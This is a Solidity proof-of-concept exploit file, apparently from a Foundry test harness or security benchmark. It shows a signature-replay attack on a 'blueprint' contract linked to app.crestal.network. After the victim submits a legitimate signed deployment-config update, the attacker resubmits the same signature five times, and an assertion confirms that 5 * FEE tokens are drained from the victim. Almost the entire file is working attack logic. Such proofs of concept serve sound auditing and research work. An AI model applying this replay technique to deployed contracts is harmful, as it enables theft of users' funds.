// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_420_L02_r1 is ExhibitHarness {
    uint256 private constant FEE = 100e18;
    bytes32 private myProjectId = bytes32(uint256(0x1234));
    bytes32 private myRequestId;
    string private updatedConfig = "updated-config";
    string private serverURL = "app.crestal.network";
    bytes private victimSig;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        address victim = vm.addr(0xB0B);
        address attacker = vm.addr(0xA11CE2);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _setupPayment();
        uint256 balBeforeReplay = _victimSetup(victim);
        _replayAttack(victim, attacker, balBeforeReplay);
    }

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), FEE);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), FEE);
    }

    function _victimSetup(address victim) private returns (uint256 balBeforeReplay) {
        mockToken.mint(victim, 1000e18);

        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        vm.prank(victim);
        myRequestId = blueprint.createAgentWithToken(
            myProjectId,
            "proposal",
            address(0),
            "server",
            address(mockToken)
        );

        address worker = address(0x123456);
        vm.prank(worker);
        blueprint.submitDeploymentRequest(myProjectId, myRequestId);

        bytes32 digest = blueprint.getRequestDeploymentDigest(myProjectId, updatedConfig, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xB0B, digest);
        victimSig = abi.encodePacked(r, s, v);

        // Legitimate victim update; this exposes the reusable signature on-chain.
        vm.prank(victim);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken),
            myProjectId,
            myRequestId,
            updatedConfig,
            victimSig
        );

        balBeforeReplay = mockToken.balanceOf(victim);
    }

    function _replayAttack(address victim, address attacker, uint256 balBeforeReplay) private {
        for (uint256 i = 0; i < 5; i++) {
            vm.prank(attacker);
            blueprint.updateWorkerDeploymentConfigWithSig(
                address(mockToken),
                myProjectId,
                myRequestId,
                updatedConfig,
                victimSig
            );
        }

        uint256 balAfter = mockToken.balanceOf(victim);
        assertEq(balBeforeReplay - balAfter, 5 * FEE, "replay did not drain victim");
    }
}
